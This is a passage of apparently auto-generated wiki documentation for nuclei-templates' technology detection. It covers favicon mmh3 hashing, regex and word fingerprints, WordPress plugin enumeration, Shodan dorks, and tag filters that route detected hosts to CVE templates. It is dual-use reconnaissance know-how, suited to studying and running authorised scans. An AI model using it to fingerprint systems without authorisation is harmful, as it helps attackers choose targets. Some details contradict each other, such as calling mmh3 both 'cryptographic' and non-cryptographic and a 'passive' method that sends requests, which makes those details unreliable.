    FingerprintHubMatchers --> TechTags
```

**Sources:** [http/technologies/tech-detect.yaml:1-1000](), [http/technologies/fingerprinthub-web-fingerprints.yaml:1-700]()

---

## Detection Method 3: WordPress Plugin Enumeration

### Overview and Version Tracking

WordPress plugin detection templates enumerate plugins by requesting plugin paths (usually `/wp-content/plugins/<plugin-name>/readme.txt`) and parsing plugin-specific content for presence and version.

- Over 84 popular plugins are tracked.
- A daily scraper GitHub Action queries the WordPress.org plugin repository for version updates.
- Detected versions enable precision vulnerability matching in CVE templates.

**Readme.txt Version Extraction Example:**

```
=== Plugin Name ===
Contributors: author
Tags: ...
Requires at least: 5.0
Tested up to: 6.4
Stable tag: 1.2.3
```

Detection templates parse the `Stable tag:` field to identify installed versions.

### Data Flow Diagram

```mermaid
graph LR
    Scraper["wordpress-plugins-update GitHub Action<br/>Runs daily"]
    WPAPI["WordPress.org Plugin Directory API"]
    VersionFiles["helpers/wordpress/plugin-versions.txt"]
    WPDetection["wordpress-detect.yaml<br/>Plugin presence/version detection"]
    PluginVuln["Vulnerability Templates<br/>Plugin-specific exploits"]
    
    Scraper --> WPAPI
    WPAPI --> VersionFiles
    VersionFiles --> WPDetection
    VersionFiles --> PluginVuln
```

**Sources:** [http/cves/2024/CVE-2024-1380.yaml:1-45](), [http/cves/2024/CVE-2024-6420.yaml:1-62]()

---

## Integration with Vulnerability Scanning

### Tag-Based Template Execution Filtering

Technology detection produces tags that act as gatekeepers for exhaustion of vulnerability and workflow templates. This prevents extraneous scanning against unrelated targets.

**Tag Propagation Workflow:**

```mermaid
graph TB
    subgraph DetectionPhase["Detection Phase"]
        FavIcon["favicon-detect.yaml<br/>Detects Spring Boot"]
        TechDetect["tech-detect.yaml<br/>Detects Jira"]
    end
    
    subgraph Tags["Aggregated Tags"]
        Tags["tags:<br/>tech,spring-boot,<br/>jira,atlassian"]
    end
    
    subgraph TemplateSelection["Template Selection"]
        Filter["Nuclei Engine: Tag Filter"]
        SpringCVEs["Spring Boot CVE Templates<br/>tags: cve,spring-boot"]
        JiraWorkflow["Jira Workflow<br/>tags: jira,workflow"]
        Misconfigs["Misconfiguration Templates<br/>tags: misconfig"]
    end
    
    subgraph ExecutionResults["Execution Results"]
        CVEReport["CVE-2024-XXXX<br/>Spring Boot RCE"]
        JiraReport["Jira Panel Default Creds"]
    end
    
    FavIcon --> Tags
    TechDetect --> Tags
    
    Tags --> Filter
    Filter --> SpringCVEs
    Filter --> JiraWorkflow
    Filter --> Misconfigs
    
    SpringCVEs --> CVEReport
    JiraWorkflow --> JiraReport
```

**Example:** WebLogic security workflow triggers only after `tech:weblogic` detection succeeds:

```yaml
workflows:
  - template: http/technologies/weblogic-detect.yaml
    subtemplates:
      - tags: weblogic
```

**Sources:** [workflows/weblogic-workflow.yaml:1-11]()

---

## Detection Template Metadata Standards

Detection templates standardize metadata fields for consistency and external system integration.

```yaml
info:
  name: "Technology Name - Detect"
  author: "contributor1,contributor2"
  severity: info
  description: |
    Brief explanation of the detection
  reference:
    - https://official-doc-url
    - https://github.com/projectdiscovery
  metadata:
    verified: true
    max-request: 1
    shodan-query: 'http.title:"Technology Name"'
    fofa-query: 'title="Technology Name"'
  tags: tech,technology-name,detect
```

| Field         | Purpose                                  | Example                       |
|---------------|------------------------------------------|-------------------------------|
| `severity`    | Must be `info` to signify detection only | `info`                        |
| `verified`    | Indicates testing/validation status       | `true`                       |
| `max-request` | Rate limiting for detection template      | `1` or `2`                   |
| `shodan-query`| Shodan dork for quick reconnaissance      | `http.title:"Gitea"`         |
| `tags`        | Technology and detection category tags    | `tech,gitea,detect`          |

**Shodan and FOFA queries** embedded in metadata assist in external discovery and validation.

**Sources:** [http/technologies/gitea-detect.yaml:1-15](), [http/iot/ip-webcam.yaml:12](), [http/technologies/nperf-server-detect.yaml:14]() 

---

## Detection Output and Extractors

### Metadata Extraction

Extractors within detection templates capture detailed info such as version numbers or configuration from responses:

```yaml
extractors:
  - type: regex
    part: body
    group: 1
    regex:
      - "Powered by Gitea Version: ([\\d.]+)"
      - 'theme-gitea-auto.css\\?v=([0-9a-z+-.~]+)'
```

Other extractor types include:

| Type   | Use Case                        |
|--------|--------------------------------|
| `regex`| Matching HTML or text patterns  |
| `kval` | Extracting HTTP header values   |
| `json` | Parsing JSON response fields    |

Example extracting a version from HTTP headers:

```yaml
extractors:
  - type: regex
    part: header
    group: 1
    regex:
      - '(?i)Server:\s+HYPERPLANNING\s+([0-9.\s\-]+)'
```

**Sources:** [http/technologies/gitea-detect.yaml:36-43](), [http/exposed-panels/hyperplanning-panel.yaml:32-35]()

---

## Detection Performance Optimization

- Templates use **stop-at-first-match** to halt redundant requests when a match is found.
- **Redirects are followed**, but capped at 2 to avoid loops.
- Matchers are optimized with logical operators (`or`, `and`) to balance speed and accuracy.
  
Example:

```yaml
stop-at-first-match: true
host-redirects: true
max-redirects: 2
matchers-condition: or
```

| Template                             | Max Requests | Paths Checked | Redirect Support |
|------------------------------------|--------------|---------------|------------------|
| favicon-detect.yaml                 | 2            | 2             | Yes              |
| tech-detect.yaml                   | 1            | 1             | Yes              |
| fingerprinthub-web-fingerprints.yaml | 1            | 1             | Yes              |
| gitea-detect.yaml                  | 1            | 1             | No               |

**Sources:** [http/technologies/favicon-detect.yaml:14-25](), [http/technologies/tech-detect.yaml:7-17](), [http/technologies/fingerprinthub-web-fingerprints.yaml:12-22]()

---

## Detection System Extension Points

### Adding New Favicon Hashes

Steps to add new favicon-based detection:

1. Obtain the favicon binary.
2. Generate a base64-encoded string using Python's `base64.encodebytes`.
3. Compute mmh3 32-bit hash on the base64 string.
4. Add the hash as a matcher in `favicon-detect.yaml`:

```yaml
- type: dsl
  name: "new-tech"
  dsl:
    - 'status_code==200 && ("HASH_VALUE" == mmh3(base64_py(body)))'
```

### Adding New Pattern Matchers

To add a new regex or word-based technology signature:

1. Identify unique strings, HTML comments, or meta tags in target responses.
2. Insert matchers in either `tech-detect.yaml` or `fingerprinthub-web-fingerprints.yaml` like so:

```yaml
- type: regex
  name: "new-tech"
  regex:
    - 'UniquePatternWithVersion ([\\d.]+)'
  condition: or
  part: body
```

### Adding WordPress Plugin Detection

1. Identify the plugin slug from WordPress.org.
2. Create detection templates requesting:

```yaml
path:
  - "{{BaseURL}}/wp-content/plugins/plugin-slug/readme.txt"
matchers:
  - type: word
    words:
      - "=== Plugin Name ==="
      - "Stable tag:"
    condition: and
```
3. Update the daily scraper for version tracking.

**Sources:** [http/technologies/favicon-detect.yaml:26-35](), [http/technologies/tech-detect.yaml:20-35](), [http/cves/2024/CVE-2024-1380.yaml:24-27]()

---

## Detection Accuracy and False Positives

### Strategies to Reduce False Positives

- **Multi-condition matching**: Require all indicators to match simultaneously (`condition: and`).
- **Status code checks**: Confirm HTTP 200 responses before trusting content.
- **Negative matching**: Exclude content with disqualifying strings.
- **Part-specific matching**: Restrict matchers to headers or bodies to reduce noise.

Example:

```yaml
- type: word
  condition: and
  name: "360-enterprise-security"
  words:
    - 360entinst
    - 关于全网部署360私有云的通知
```

### Confidence Levels by Matcher Type

| Matcher Type        | Confidence | Rationale                                 |
|---------------------|------------|-------------------------------------------|
| Favicon hash (mmh3) | Very High  | Unique hash with minimal collision risk  |
| Multi-AND patterns  | High       | Multiple independent confirmations       |
| Single regex        | Medium     | May have false matches                    |
| Generic word match  | Low        | Common words could appear in unrelated content |

**Sources:** [http/technologies/fingerprinthub-web-fingerprints.yaml:80-85](), [http/misconfiguration/gitea-public-signup.yaml:28-43]()

---

## Summary

The Technology Detection System orchestrates a multi-layered approach to discovering and fingerprinting web technologies, significantly enhancing the precision and relevance of subsequent vulnerability scanning:

- **Favicon Detection:** Utilizes mmh3 hashing on base64-encoded favicons to uniquely identify 1000+ technologies.
- **Pattern Matching:** Employs regex and word matchers from Wappalyzer and FingerprintHub datasets, scanning 3000+ technology signatures.
- **WordPress Plugin Enumeration:** Tracks 84+ plugins with automated daily version scraping for precise vulnerability correlation.

Detection results emit technology tags that enable targeted workflow orchestration and vulnerability template execution, optimizing scan coverage and minimizing false positives.

Efficiency is enforced through request capping, redirect handling, and matcher conditional logic. Detection templates strictly use `severity: info` to separate technology identification from vulnerability reporting.

This structured, extensible system supports rapid expansion and integrates tightly with the vulnerability and workflow subsystems, forming a foundational component of nuclei-templates' scanning architecture.

**Sources:**  
[http/technologies/favicon-detect.yaml:1-1500](),  
[http/technologies/tech-detect.yaml:1-1000](),  
[http/technologies/fingerprinthub-web-fingerprints.yaml:1-700](),  
[workflows/weblogic-workflow.yaml:1-11]()

---

# Page: Favicon-Based Detection

# Favicon-Based Detection

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [http/cves/2022/CVE-2022-28033.yaml](http/cves/2022/CVE-2022-28033.yaml)
- [http/cves/2022/CVE-2022-31260.yaml](http/cves/2022/CVE-2022-31260.yaml)
- [http/cves/2023/CVE-2023-49494.yaml](http/cves/2023/CVE-2023-49494.yaml)
- [http/cves/2024/CVE-2024-1380.yaml](http/cves/2024/CVE-2024-1380.yaml)
- [http/cves/2024/CVE-2024-6420.yaml](http/cves/2024/CVE-2024-6420.yaml)
- [http/cves/2024/CVE-2024-8963.yaml](http/cves/2024/CVE-2024-8963.yaml)
- [http/exposed-panels/actifio-panel.yaml](http/exposed-panels/actifio-panel.yaml)
- [http/exposed-panels/adapt-panel.yaml](http/exposed-panels/adapt-panel.yaml)
- [http/exposed-panels/aethra-panel.yaml](http/exposed-panels/aethra-panel.yaml)
- [http/exposed-panels/cyberpanel-panel.yaml](http/exposed-panels/cyberpanel-panel.yaml)
- [http/exposed-panels/deepmail-panel.yaml](http/exposed-panels/deepmail-panel.yaml)
- [http/exposed-panels/gitea-login.yaml](http/exposed-panels/gitea-login.yaml)
- [http/exposed-panels/hyperplanning-panel.yaml](http/exposed-panels/hyperplanning-panel.yaml)
- [http/exposed-panels/pronote-panel.yaml](http/exposed-panels/pronote-panel.yaml)
- [http/exposed-panels/quest-panel.yaml](http/exposed-panels/quest-panel.yaml)
- [http/exposed-panels/skeepers-panel.yaml](http/exposed-panels/skeepers-panel.yaml)
- [http/iot/ip-webcam.yaml](http/iot/ip-webcam.yaml)
- [http/miscellaneous/azure-blob-core-detect.yaml](http/miscellaneous/azure-blob-core-detect.yaml)
- [http/misconfiguration/atlantis-dashboard.yaml](http/misconfiguration/atlantis-dashboard.yaml)
- [http/misconfiguration/gitea-public-signup.yaml](http/misconfiguration/gitea-public-signup.yaml)
- [http/misconfiguration/https-to-http-redirect.yaml](http/misconfiguration/https-to-http-redirect.yaml)
- [http/technologies/appdynamics-rum-detect.yaml](http/technologies/appdynamics-rum-detect.yaml)
- [http/technologies/bigip-config-utility-detect.yaml](http/technologies/bigip-config-utility-detect.yaml)
- [http/technologies/favicon-detect.yaml](http/technologies/favicon-detect.yaml)
- [http/technologies/fingerprinthub-web-fingerprints.yaml](http/technologies/fingerprinthub-web-fingerprints.yaml)
- [http/technologies/gitea-detect.yaml](http/technologies/gitea-detect.yaml)
- [http/technologies/hubble-detect.yaml](http/technologies/hubble-detect.yaml)
- [http/technologies/tech-detect.yaml](http/technologies/tech-detect.yaml)

</details>



## Purpose and Scope

This document describes the favicon-based technology detection system implemented in nuclei-templates. Favicon detection uses cryptographic hashing of website favicon images to identify web technologies, frameworks, and services. The system employs the MurmurHash3 (mmh3) algorithm combined with base64 Python-style encoding to generate unique signatures for over 1,000 different technologies.

For general technology fingerprinting using body content and headers, see [Fingerprint and Pattern Matching](#4.2). For CMS-specific detection methods, see [WordPress Plugin Detection](#4.3).

Sources: [http/technologies/favicon-detect.yaml:1-16]()

---

## Detection Methodology

Favicon-based detection relies on the fact that many web applications, frameworks, and services ship with distinctive default favicon.ico files. By computing a hash of the favicon content, we can create a unique fingerprint that identifies the technology regardless of domain name, server configuration, or other variable factors.

### Hash Algorithm: MurmurHash3

The system uses MurmurHash3 (mmh3), a non-cryptographic hash function known for:
- Fast computation speed
- Good distribution of hash values
- Consistent results across platforms
- 32-bit signed integer output

### Encoding: base64_py

Before hashing, favicon data is processed using `base64_py()`, a Nuclei DSL helper function that mimics Python's base64 encoding behavior. This standardizes the input format for consistent hash generation across different favicon retrieval methods.

Sources: [http/technologies/favicon-detect.yaml:26-36]()

---

## Template Structure

The favicon detection template is implemented in a single YAML file containing over 1,000 individual matchers. Each matcher represents a unique technology signature.

### Template Metadata

```yaml
id: favicon-detect

info:
  name: favicon-detection
  author: un-fmunozs,DhiyaneshDk,idealphase,rxerium
  severity: info
  reference:
    - https://twitter.com/brsn76945860/status/1171233054951501824
    - https://gist.github.com/yehgdotnet/b9dfc618108d2f05845c4d8e28c5fc6a
    - https://medium.com/@Asm0d3us/weaponizing-favicon-ico-for-bugbounties-osint-and-what-not-ace3c214e139
    - https://github.com/devanshbatham/FavFreak
    - https://github.com/sansatart/scrapts/blob/master/shodan-favicon-hashes.csv
  metadata:
    max-request: 2
  tags: tech,favicon,discovery
```

The template makes a maximum of 2 HTTP requests per target, checking two common favicon paths.

### Request Paths

The template attempts to retrieve favicons from two standard locations:

| Path | Purpose |
|------|---------|
| `/favicon.ico` | Root-level favicon (most common) |
| `/images/favicon.ico` | Alternative subdirectory location |

The template configuration uses `stop-at-first-match: true` to optimize performance by halting after the first successful detection.

Sources: [http/technologies/favicon-detect.yaml:1-25]()

---

## Detection Workflow

```mermaid
flowchart TB
    Start["Target URL"] --> Req1["GET /favicon.ico"]
    Req1 --> Check1{"Status 200?"}
    Check1 -->|No| Req2["GET /images/favicon.ico"]
    Check1 -->|Yes| Download1["Download Favicon"]
    Req2 --> Check2{"Status 200?"}
    Check2 -->|No| NoMatch["No Detection"]
    Check2 -->|Yes| Download2["Download Favicon"]
    
    Download1 --> Encode1["base64_py(body)"]
    Download2 --> Encode1
    Encode1 --> Hash["mmh3(encoded_data)"]
    Hash --> Compare["Compare against 1000+ signatures"]
    Compare --> Match{"Hash matches?"}
    Match -->|Yes| Identify["Identify Technology"]
    Match -->|No| NoMatch
    
    Identify --> Output["Report: Technology Name"]
    NoMatch --> End["No Technology Found"]
    Output --> End
```

**Diagram: Favicon Detection Process Flow**

The detection workflow follows these steps:
1. Request favicon from primary path (`/favicon.ico`) [http/technologies/favicon-detect.yaml:20]()
2. If not found, attempt secondary path (`/images/favicon.ico`) [http/technologies/favicon-detect.yaml:21]()
3. Download favicon binary content
4. Apply `base64_py()` encoding to normalize data [http/technologies/favicon-detect.yaml:31]()
5. Calculate mmh3 hash of encoded content [http/technologies/favicon-detect.yaml:31]()
6. Compare hash against signature database [http/technologies/favicon-detect.yaml:28-1866]()
7. Report matching technology if found

Sources: [http/technologies/favicon-detect.yaml:17-25]()

---

## Hash Calculation Process

### DSL Matcher Syntax

Each technology signature is defined using a DSL (Domain Specific Language) matcher:

```yaml
      - type: dsl
        name: "spring-boot"
        dsl:
          - "status_code==200 && (\"116323821\" == mmh3(base64_py(body)))"
```

### Matcher Components

| Component | Description | Example |
|-----------|-------------|---------|
| `type: dsl` | Specifies DSL-based matching | Required for hash comparison |
| `name` | Technology identifier | `"spring-boot"`, `"ictbroadcast"`, `"proxmox"` |
| `status_code==200` | Validates successful response | Ensures favicon was retrieved |
| `mmh3(base64_py(body))` | Hash calculation chain | Processes response body |
| Hash value | Expected signature | `"116323821"`, `"-60395993"`, `"213144638"` |

### Function Chain Execution

```mermaid
flowchart LR
    Body["HTTP Response Body<br/>(binary favicon data)"] --> Base64["base64_py()"]
    Base64 --> Encoded["Base64-encoded string<br/>(Python-style)"]
    Encoded --> MMH3["mmh3()"]
    MMH3 --> Hash["32-bit signed integer<br/>(hash signature)"]
    Hash --> Compare["String comparison<br/>against expected value"]
```

**Diagram: Hash Calculation Function Chain**

Sources: [http/technologies/favicon-detect.yaml:26-36]()

---

## Technology Signatures Database

### Signature Coverage Statistics

The template contains signatures for diverse technology categories:

| Category | Example Technologies | Approximate Count |
|----------|---------------------|-------------------|
| Application Servers | Apache Tomcat, Spring Boot, Jetty | 50+ |
| Enterprise Software | SAP NetWeaver, VMware Horizon, Atlassian | 100+ |
| Network Equipment | Cisco, Ubiquiti, Palo Alto, Fortinet | 150+ |
| Monitoring/Management | Prometheus, Zabbix, Netdata, PRTG | 80+ |
| Cloud Platforms | Docker, OpenStack, Kubernetes | 40+ |
| CMS/Frameworks | GitLab, Magento, Drupal, Moodle | 120+ |
| Security Appliances | pfSense, SonicWall, Sophos, Fortinet | 100+ |
| IoT/Cameras | Dahua, Axis, Hikvision, Mobotix | 80+ |

### Example Signatures

**Network/Infrastructure Technologies:**

```yaml
      - type: dsl
        name: "proxmox"
        dsl:
          - "status_code==200 && (\"213144638\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "cisco-meraki"
        dsl:
          - "status_code==200 && (\"163842882\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "ubiquiti-aircube"
        dsl:
          - "status_code==200 && (\"1249285083\" == mmh3(base64_py(body)))"
```

**Development/DevOps Tools:**

```yaml
      - type: dsl
        name: "spring-boot"
        dsl:
          - "status_code==200 && (\"116323821\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "atlassian-jira"
        dsl:
          - "status_code==200 && (\"981867722\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "openstack"
        dsl:
          - "status_code==200 && (\"786533217\" == mmh3(base64_py(body)))"
```

**Enterprise Applications:**

```yaml
      - type: dsl
        name: "oracle"
        dsl:
          - "status_code==200 && (\"1414300307\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "atlassian"
        dsl:
          - "status_code==200 && (\"743365239\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "atlassian-confluence"
        dsl:
          - "status_code==200 && (\"-305179312\" == mmh3(base64_py(body)))"
```

Sources: [http/technologies/favicon-detect.yaml:28-1866]()

---

## Signature Mapping

### Code-to-Technology Mapping

```mermaid
graph LR
    subgraph "Favicon File"
        F1["favicon.ico binary"]
    end
    
    subgraph "Hash Generation"
        B1["base64_py()"] --> H1["mmh3()"]
        H1 --> S1["116323821"]
        H1 --> S2["-60395993"]
        H1 --> S3["213144638"]
        H1 --> S4["1414300307"]
    end
    
    subgraph "Technology Identification"
        S1 --> T1["spring-boot"]
        S2 --> T2["ictbroadcast"]
        S3 --> T3["proxmox"]
        S4 --> T4["oracle"]
    end
    
    F1 --> B1
```

**Diagram: Hash-to-Technology Signature Mapping**

### Multiple Signatures per Technology

Some technologies have multiple favicon signatures representing different versions or configurations:

```yaml
      - type: dsl
        name: "atlassian"
        dsl:
          - "status_code==200 && (\"743365239\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "atlassian"
        dsl:
          - "status_code==200 && (\"628535358\" == mmh3(base64_py(body)))"

      - type: dsl
        name: "atlassian"
        dsl:
          - "status_code==200 && (\"705143395\" == mmh3(base64_py(body)))"
```

This approach accounts for:
- Different product versions
- Regional variants
- Custom branding modifications
- Update-related favicon changes

Sources: [http/technologies/favicon-detect.yaml:90-93](), [http/technologies/favicon-detect.yaml:110-113](), [http/technologies/favicon-detect.yaml:140-143]()

---

## Integration with Nuclei Scanner

### Template Execution Context

```mermaid
flowchart TB
    subgraph "Nuclei Engine"
        Engine["Nuclei Scanner"]
        Queue["Target Queue"]
    end
    
    subgraph "favicon-detect.yaml"
        Template["Template Definition"]
        Matchers["1000+ DSL Matchers"]
    end
    
    subgraph "Target Processing"
        Target["https://example.com"]
        Req["HTTP GET Request"]
        Resp["Response Handler"]
    end
    
    subgraph "DSL Functions"
        Base64["base64_py() function"]
        MMH3["mmh3() function"]
    end
    
    Engine --> Template
    Queue --> Target
    Template --> Req
    Target --> Req
    Req --> Resp
    Resp --> Base64
    Base64 --> MMH3
    MMH3 --> Matchers
    Matchers --> Result["Detection Result"]
```

**Diagram: Nuclei Template Execution Architecture**

### Command Line Usage

The favicon detection template is automatically included when scanning with the `tech` tag:

```bash
# Scan with all technology detection templates
nuclei -u https://target.com -t http/technologies/ -tags tech

# Scan specifically with favicon detection
nuclei -u https://target.com -t http/technologies/favicon-detect.yaml

# Scan multiple targets from file
nuclei -l targets.txt -t http/technologies/favicon-detect.yaml -o results.txt
```

### Output Format

Detection results are emitted as informational findings:

```
[favicon-detection] [http] [info] https://example.com [spring-boot]
[favicon-detection] [http] [info] https://gitlab.company.com [atlassian]
[favicon-detection] [http] [info] https://vpn.company.com [proxmox]
```

Sources: [http/technologies/favicon-detect.yaml:1-16]()

---

## Performance Characteristics

### Request Optimization

| Feature | Implementation | Benefit |
|---------|---------------|---------|
| `max-request: 2` | Limits requests per target | Reduces scan time |
| `stop-at-first-match: true` | Stops after first path succeeds | Avoids redundant requests |
| `host-redirects: true` | Follows redirects | Handles CDN scenarios |
| `max-redirects: 2` | Limits redirect chains | Prevents infinite loops |

### Matcher Efficiency

The template uses `matchers-condition: or` behavior (implicit for multiple named matchers), allowing the scanner to:
1. Evaluate all matchers in parallel
2. Report multiple matches if present (e.g., load balancers with multiple backend technologies)
3. Short-circuit evaluation on first match in stop-at-first-match mode

Sources: [http/technologies/favicon-detect.yaml:14-25]()

---

## Common Detection Scenarios

### Enterprise Infrastructure

Frequently detected enterprise technologies include:

| Technology | Hash Signature | Typical Context |
|------------|----------------|-----------------|
| Oracle | `1414300307` | Database, ERP systems |
| Atlassian Jira | `981867722` | Issue tracking systems |
| Atlassian Confluence | `-305179312` | Collaboration software |
| Spring Boot | `116323821` | Java-based web applications |
| OpenStack | `786533217` | Cloud computing platforms |

### Network Infrastructure

Common network equipment signatures:

| Vendor | Product | Hash Signature |
|--------|---------|----------------|
| Proxmox | Virtual Environment | `213144638` |
| Cisco | Meraki | `163842882` |
| Ubiquiti | AirCube | `1249285083` |
| Pi-Star | Digital Voice | `432733105` |

Sources: [http/technologies/favicon-detect.yaml:28-1866]()

---

## Advantages and Limitations

### Advantages of Favicon Detection

1. **Version Independence**: Favicon hashes remain stable across minor version updates
2. **Language Agnostic**: Works regardless of server-side language or framework
3. **Passive Detection**: No invasive probing required
4. **Low False Positives**: Unique hash signatures minimize misidentification
5. **CDN Resilient**: Works even when content is delivered via CDN
6. **Fast Execution**: Single HTTP request per detection

### Limitations

1. **Custom Favicons**: Organizations using custom favicons won't match
2. **Favicon Changes**: Major updates may introduce new favicon hashes
3. **Missing Favicons**: Not all applications serve a favicon
4. **Hash Collisions**: Theoretically possible (though extremely rare)
5. **Multiple Technologies**: Single host may have multiple favicons (requires multiple matchers)

### Complementary Detection Methods

Favicon detection should be combined with:
- Body content analysis ([tech-detect.yaml]())
- Header fingerprinting
- JavaScript library detection
- Version-specific signature matching

Sources: [http/technologies/favicon-detect.yaml:1-1866](), [http/technologies/tech-detect.yaml:1-100]()

---

## Maintenance and Updates

### Adding New Signatures

New technology signatures are contributed via pull requests following this process:

1. Identify target technology favicon
2. Calculate hash: `echo "data" | python -c "import mmh3,sys,base64; print(mmh3.hash(base64.b64encode(sys.stdin.buffer.read())))"`
3. Add DSL matcher to template [http/technologies/favicon-detect.yaml:28-1866]()
4. Test against known instances
5. Submit PR to nuclei-templates repository

### Signature Verification

The template undergoes continuous validation through:
- Automated testing against honeypot infrastructure
- Community feedback on false positives
- Regular audits of detection accuracy
- Integration with the weak matcher check workflow

Sources: [http/technologies/favicon-detect.yaml:1-16](), Referenced from high-level architecture diagrams in context

---

## Related Detection Templates

The favicon detection system is one component of the broader technology detection framework:

| Template | Focus Area | Signature Count |
|----------|-----------|-----------------|
| `favicon-detect.yaml` | Favicon hash matching | 1000+ |
| `tech-detect.yaml` | Body/header analysis | 3000+ |
| `fingerprinthub-web-fingerprints.yaml` | Comprehensive fingerprinting | 3000+ |
| `wordpress-detect/` | WordPress plugin detection | 84+ |

For information about pattern-based detection methods, see [Fingerprint and Pattern Matching](#4.2).

Sources: [http/technologies/favicon-detect.yaml:1-1866](), [http/technologies/tech-detect.yaml:1-50](), [http/technologies/fingerprinthub-web-fingerprints.yaml:1-50]()

---

# Page: Fingerprint and Pattern Matching

# Fingerprint and Pattern Matching

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [http/cves/2024/CVE-2024-1380.yaml](http/cves/2024/CVE-2024-1380.yaml)
- [http/exposed-panels/gitea-login.yaml](http/exposed-panels/gitea-login.yaml)
- [http/misconfiguration/gitea-public-signup.yaml](http/misconfiguration/gitea-public-signup.yaml)
- [http/technologies/Wix-detect.yaml](http/technologies/Wix-detect.yaml)
- [http/technologies/bigcommerce-detect.yaml](http/technologies/bigcommerce-detect.yaml)
- [http/technologies/bigip-config-utility-detect.yaml](http/technologies/bigip-config-utility-detect.yaml)
- [http/technologies/bitrix-detect.yaml](http/technologies/bitrix-detect.yaml)
- [http/technologies/blogger-detect.yaml](http/technologies/blogger-detect.yaml)
- [http/technologies/concrete5-detect.yaml](http/technologies/concrete5-detect.yaml)
- [http/technologies/django-detect.yaml](http/technologies/django-detect.yaml)
- [http/technologies/expressionengine-detect.yaml](http/technologies/expressionengine-detect.yaml)
- [http/technologies/fingerprinthub-web-fingerprints.yaml](http/technologies/fingerprinthub-web-fingerprints.yaml)
- [http/technologies/flask-detect.yaml](http/technologies/flask-detect.yaml)
- [http/technologies/gitea-detect.yaml](http/technologies/gitea-detect.yaml)
- [http/technologies/mezzanine-cms-detect.yaml](http/technologies/mezzanine-cms-detect.yaml)
- [http/technologies/opencart-detect.yaml](http/technologies/opencart-detect.yaml)
- [http/technologies/oscommerce-detect.yaml](http/technologies/oscommerce-detect.yaml)
- [http/technologies/shopify-detect.yaml](http/technologies/shopify-detect.yaml)
- [http/technologies/silverstripe-detect.yaml](http/technologies/silverstripe-detect.yaml)
- [http/technologies/squarespace-detect.yaml](http/technologies/squarespace-detect.yaml)
- [http/technologies/tech-detect.yaml](http/technologies/tech-detect.yaml)
- [http/technologies/weebly-detect.yaml](http/technologies/weebly-detect.yaml)

</details>



## Purpose and Scope

This document delves into the fingerprinting and pattern matching techniques employed in the nuclei-templates repository, focusing on body content analysis, HTTP header inspection, and integration with FingerprintHub. These detection mechanisms work together to identify over 3,000 web technologies including CMS, ecommerce platforms, frameworks, and infrastructure components via distinct textual, regex-based, and header-based signatures.

These methods complement favicon-based detection detailed in section [Favicon-Based Detection](#4.1). For specialized WordPress plugin detection, see [WordPress Plugin Detection](#4.3).

---

## Pattern Matching Architecture

Fingerprint and pattern matching is structured as a modular detection pipeline that independently analyzes different parts of an HTTP response to identify technology cues. The main mechanisms are:

- **Body Content Analysis** using regex and word matchers on HTML, scripts, and metadata.
- **Header Inspection** analyzing server and custom HTTP headers.
- **FingerprintHub Integration** providing a vast database of simplified word matchers for speed and broad coverage.

The detection results produce technology identifiers (tags marked `tech`) that feed higher-level workflows for vulnerability scanning and exploitation.

### Pattern Matching Detection Flow Diagram

```mermaid
graph TB
    HTTP["HTTP Response"]

    subgraph BodyAnalysis["Body Content Analysis"]
        REGEX["Regex Matchers<br/>tech-detect.yaml"]
        WORD["Word Matchers<br/>fingerprinthub-web-fingerprints.yaml"]
    end

    subgraph HeaderAnalysis["Header Inspection"]
        SERVER["Server Header"]
        CUSTOM["Custom Headers<br/>X-Powered-By, Set-Cookie"]
        LOCATION["Location Header"]
    end

    subgraph Matchers["Matcher Types"]
        WORDM["type: word"]
        REGEXM["type: regex"]
        DSLM["type: dsl"]
    end

    HTTP --> BodyAnalysis
    HTTP --> HeaderAnalysis

    REGEX --> REGEXM
    WORD --> WORDM
    SERVER --> WORDM
    CUSTOM --> WORDM
    LOCATION --> DSLM

    REGEXM --> RESULT["Technology Identified"]
    WORDM --> RESULT
    DSLM --> RESULT

    RESULT --> TAGS["tags: tech"]
```

Sources: [http/technologies/tech-detect.yaml:1-50](), [http/technologies/fingerprinthub-web-fingerprints.yaml:1-50]()

---

## Body Content Analysis

Body content analyzers target the HTML response body to reveal unique technology markers such as:

- HTML tags, attribute keys, and values.
- JavaScript variables, object presence, or script URLs.
- Meta tags and HTML comments.
- CSS references and theme identifiers.

Two major forms are employed:

### Regex-Based Detection (tech-detect.yaml)

This uses regular expressions to extract both broad and complex patterns indicative of various technologies.

#### Regex Matcher Attributes

| Field          | Description                                   | Example                        |
|----------------|-----------------------------------------------|--------------------------------|
| `type: regex`  | Specifies regex-based matcher                  |                                 |
| `regex:`       | List of regex patterns matching content       | `<html id="XenForo"`           |
| `condition:`   | Boolean condition (`and` / `or`) among regexes| `or`                          |
| `part:`        | HTTP response part scanned                     | `body`, `header`               |

#### Example: XenForo Detection

```yaml
- type: regex
  name: xenforo
  regex:
    - "(?:jQuery\\.extend\\(true, XenForo|Forum software by XenForo™|<!--XF:branding|<html[^>]+id=\"XenForo\")"
    - '<html id="XF" '
  condition: or
  part: body
```

Multiple regex strings combined via `or` allow flexibility in identifying the technology from various page-snippets.

#### Example: Atlassian Jira (word matcher with AND condition)

```yaml
- type: word
  name: atlassian-jira
  words:
    - "Project Management Software"
    - "atlassian.com/software/jira"
  condition: and
  part: body
```

This composite matcher ensures detection accuracy by requiring all specified words.

Sources: [http/technologies/tech-detect.yaml:19-113]()

### Common Patterns

- **Meta Tags** such as `<link id="gxtheme_css_reference">` or `<meta name="generator" content="Drupal">`.
- **Comments and Branding** like `<!-- WIKINGGRUPPEN -->` as unique fingerprints.
- **JavaScript Frameworks** identified by specific object presence or attribute keys, e.g. `ng-app` for AngularJS.

Sources: [http/technologies/tech-detect.yaml:36-852]()

---

## FingerprintHub Integration

FingerprintHub maintains a repository of simplified word matching signatures for 3,000+ web technologies. This system emphasizes speed and broadness over complex regex, allowing rapid identification.

### FingerprintHub Detection Architecture

```mermaid
graph LR
    subgraph FingerprintDB["fingerprinthub-web-fingerprints.yaml"]
        W1["Word Matcher: 08cms<br/>typeof(_08cms)"]
        W2["Word Matcher: 263-enterprise-mailbox<br/>net263.wm.custom_login"]
